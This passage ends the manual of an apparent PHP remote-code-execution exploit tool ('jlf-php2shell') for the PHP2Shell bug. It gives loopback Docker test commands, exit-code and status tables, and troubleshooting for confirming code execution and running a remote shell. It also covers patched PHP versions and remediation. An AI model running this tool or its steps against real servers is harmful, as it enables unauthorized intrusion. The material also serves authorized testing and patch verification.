printf '<?php echo "OK\n"; ?>\n' > /tmp/jlf-web/index.php
chmod 777 /tmp/jlf-web/out

docker run -d --name jlf-verify -p 127.0.0.1:18126:80 \
  -v /tmp/jlf-web:/var/www/html:rw \
  php:8.4.26-apache \
  /bin/sh -c 'cp /usr/local/etc/php/php.ini-production /usr/local/etc/php/php.ini && exec apache2-foreground'

sleep 3
curl -s -o /dev/null -w "index.php HTTP status: %{http_code}\n" http://127.0.0.1:18126/index.php
python3 scripts/verify_modphp_rce.py --url http://127.0.0.1:18126/index.php --allow-private --workers 150 --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:18126/out
```

Expected last line: `=== MODPHP-OOM VERIFY SUMMARY: 6/6 PASSED ===` (each single-command takes ~18s including the 12s worker settle). Clean up afterwards with `docker rm -f jlf-verify`.

Other verification commands inside `scripts/`:

```bash
# Unit tests (42 tests, no PHP binary needed, runs offline)
python3 -m unittest discover -s tests -v

# OOB readback verification against a loopback target
python3 scripts/verify_modphp_rce.py --url http://127.0.0.1:18126/index.php --allow-private --workers 150 --proof-mode oob

# Blind timing-only verification (checks LIKELY_EXECUTED with rce_confirmed=False)
python3 scripts/verify_modphp_rce.py --url http://127.0.0.1:18126/index.php --allow-private --workers 150 --proof-mode blind

# Classic session-lfi regression suites (requires local PHP binary; cross-SAPI also needs mod_php/FPM/cgi-fcgi)
python3 scripts/verify_session_lfi.py
python3 scripts/cross_sapi_verify.py
```

Recorded verification runs and methodology notes are in `VERIFICATION_RESULTS.txt` and `docs/VERIFICATION.md`. GitHub Actions CI (`.github/workflows/ci.yml`) runs unit tests, the `session-lfi` regressions, and a digest-pinned Docker `php:8.4.26-apache` job.

---

## 13. Exit Codes and Result Status Guide

An **exit code** is the integer the process returns to your shell when it finishes - **not** an HTTP status code. Check it immediately after running a command:
- bash / Kali / Linux / macOS: `echo $?`
- PowerShell: `$LASTEXITCODE`
- Windows CMD: `echo %ERRORLEVEL%`

| Exit code | Meaning | What to do |
| --- | --- | --- |
| `0` | **Success / goal achieved.** `exploit`: `summary.confirmed > 0` (`rce_confirmed=True` on at least one target). `shell`: all commands `rce_confirmed=True` and no unverified leftover file. `scan`: positive/vulnerable verdicts. `chains` / `offsets` / `shell-gen` / `examples`: produced output. | Read output / reports |
| `1` | **Normal negative / not confirmed - NOT a software crash** (clean summary lines, no Python `Traceback`). Check `results[].status` in JSON (see below). Also `shell` exits `1` if any command failed or a `web` cleanup file could not be verified removed. | Read `status` + `details` (below) |
| `2` | **Input / argument error** (bad flag name, missing `-u`, invalid profile name, invalid URL, >200-byte command wrapper; or `scan` inconclusive verdicts). | Fix command flags |
| `3` | **Startup disclaimer not accepted** (first non-interactive run without `--yes`, or declined). Zero target traffic sent. | Run once with `--yes` or type `y` interactively |
| `4` | **`--scope` allowlist / network policy precheck blocked run** (e.g. `--scope` precheck on `scan`). Note: on `exploit`, private-IP blocks caught per-target return as `status=FAILED` with exit `1` and `attempts=0`. | Check `--scope` or pass `--allow-private` where appropriate |
| `130` | Interrupted by operator (Ctrl+C); cleanup handlers close holders/listeners. | Re-run if needed |

### `exploit` JSON `status` field meanings when `rce_confirmed=False` (exit 1)

| `status` | Meaning | Next step |
| --- | --- | --- |
| `PREREQ_NOT_MET` | Two sub-cases: (a) `details` starts with `Preflight HTTP 404` -> URL not found, `attempts=0`, **zero OOM sent**; (b) A1/B1 leak did not reproduce after retries (`attempts=4`) -> target is not calibrated build, not `mod_php` prefork (FPM/`cli-server`), `upload_progress=Off`, patched, or worker pinning mismatch. | (a) Mount/provide real `index.php` or use an existing `.php` URL. (b) Verify exact build/SAPI/`memory_limit`; do not claim RCE. |
| `FAILED` | Runtime/transport/policy stop. If `details` mentions `private/loopback` IP, missing `--allow-private` (`attempts=0`); `Connection refused` means port is closed; `OOB collector could not bind` means `--oob-port` is occupied. | Add `--allow-private` for authorized private targets; fix port/target connectivity |
| `UNVERIFIED` | A1/B1 infoleak succeeded, but stage-3 command output could not be verified (commonly `--web-dir` not writable or `--fetch-base` URL mapping wrong). | Check `--fetch-base` URL in browser or switch to `--proof-mode oob` |
| `LIKELY_EXECUTED` | **Blind timing mode only:** multi-sample timing median matched, **no stdout verified**. `rce_confirmed=False` by design. | Use `--proof-mode web` or `oob` to obtain verified RCE |

Universal filter for confirmed RCE in scripts: **`r.get("rce_confirmed") is True`**. Never rely on blind timing for a verified-RCE claim to a client.

---

## 14. Troubleshooting Cheat Table

| Symptom / output | Cause | Exact fix |
| --- | --- | --- |
| Exit `3` instantly, 0 requests sent | First run non-interactively without `--yes` | Add `--yes` once (or run interactively and answer `y`) |
| `status=FAILED` with `private/loopback` in `details` | Private/loopback IP target without `--allow-private` | Add `--allow-private` (scope policy always applies) |
| `Preflight HTTP 404` in `details`, `attempts=0` | URL file does not exist on target (official `php:*-apache` has EMPTY `/var/www/html`) | Mount a docroot containing `index.php` or pass `-u` an existing `.php` URL |
| `status=PREREQ_NOT_MET` with `attempts=4` on real `.php` URL | Wrong PHP build for profile, `memory_limit` != 128M, PHP-FPM/`cli-server`, `upload_progress=Off`, or patched PHP | Confirm `libphp.so` build matches profile (`offsets --libphp` to compare) and SAPI is `apache2handler` prefork; otherwise target is affected-but-unsupported |
| `status=UNVERIFIED` in `web` mode | Leak OK, but temp output file fetch failed (`--web-dir` not writable by Apache user or `--fetch-base` doesn't map to `--web-dir`) | Check directory writability and test `curl https://target/<mapped-dir>/` in browser; or switch to `--proof-mode oob` |
| `status=LIKELY_EXECUTED` with exit `1` on blind | Expected behavior: blind timing only, never verified output | Use `--proof-mode web` or `oob` for `rce_confirmed=True` |
| `ValueError` about `200` bytes carrier limit | Command + proof wrapper exceeded 200 bytes | Shorten `-c` command (or shorten `--web-dir` / callback URL host); stage longer scripts via short fetch one-liners within authorized scope |
| OOB works on host but times out on Docker container | Container's `127.0.0.1` is container itself, not host collector | Use `web` mode with mounted docroot, or `--proof-mode oob --oob-bind 0.0.0.0 --callback-url http://<host-IP-reachable-from-container>/cb` |
| Interactive `shell` exits `1` with residual file warning | A `web` temp proof file could not be verified removed after retries | Remove `residual_file` path manually via your RCE session and note in report; tool never hides residual files |
| High cross-target interference in `--threads 4` | Multiple `-u` URLs pointed to the **same** server IP (parallel chains fight over its worker pool) | Keep `--threads 1` for multiple URLs on one host; parallelize only across different hosts |

---

## 15. Background on PHP2Shell Discovery, Slogan and Credits

### Why the slogan "AI Found It. AI Proves It. AI Helps Close It."
PHP2Shell was **AI-assisted in its discovery** and is closed here with verified proof and remediation:
- **Wiz Research** reported discovering its first flaw on Aug 19, 2026 using Wiz Atlas with Gemini 4 Argon and GPT-5.6 Sol (researchers Sagi Tzadik, Shir Tamari, Nir Ohfeld, Tomer Schwartz): <https://www.wiz.io/blog/php2shell-php-rce>
- **OpenAI** reported Calif (Ryan A.) identifying a critical flaw using GPT-5.6 Sol under *Patch the Planet*: <https://openai.com/index/coordinated-disclosure-of-critical-vulnerabilities/>
- **PHP Foundation** release coordination credits Calif (Ryan A.), Wiz, OpenAI Codex Security (Amy Burnett), OSTIF, and Quarkslab, with human researchers shipping the patches: <https://thephp.foundation/blog/2026/10/21/todays-php-security-release-and-how-were-strengthening-php-security/>
- Official disclosure site: <https://www.php2shell.com/>

Upstream fix floors (released October 21, 2026): **PHP 8.2.35, 8.3.36, 8.4.27, 8.5.12**. Upstream EOL branches (5.4 through 8.1) received no official upstream patch. The upstream fix commit (`01a40e89fb`, *"Avoid state corruption via bailout"*) replaces unsafe bailout longjmps with controlled unwind/femalloc cleanup.

### Remediation guidance included in client reports
1. Upgrade PHP to `>= 8.2.35` (8.2 branch), `>= 8.3.36` (8.3 branch), `>= 8.4.27` (8.4 branch), or `>= 8.5.12` (8.5 branch), or install distribution packages confirmed to backport commit `01a40e89fb`. Restart Apache / PHP-FPM pools to reload patched binaries.
2. Verify the fix by re-testing: patched builds use unwind/femalloc cleanup and must fail closed (`rce_confirmed=False`).
3. Treat `session.upload_progress.enabled=Off` and ingress body-size limits as partial hardening only - `session.upload_progress.cleanup=On` (default) does **not** stop PHP2Shell.

### Legal, licensing and attribution
- **Authorized testing only:** use solely on systems you own or have explicit written authorization to test. `modphp-oom` is disruptive to PHP workers by design. Startup consent is a user-agreement flow, not legal authorization.
- Author / brand: **Jake / jakelo.ai**, licensed under **MIT** (see `LICENSE`). Full attribution, non-affiliation statement, clean-room implementation note, and credits are in `NOTICE` and `THIRD_PARTY_NOTICES.md`.
- `jlf-php2shell` is independent and is not affiliated with or endorsed by PHP Group, the PHP Foundation, Wiz, OpenAI, Google, Calif, 9bie, devploit, or php2shell.com.
- Further reading inside the repository: **`MANUAL.md`** (15-section full reference), **`docs/CLI_HELP_SCREENS.txt`** (raw `--help` + full `examples` output), **`docs/PLUGIN_DEV.md`**, **`SECURITY.md`**, and **`VERIFICATION_RESULTS.txt`**.
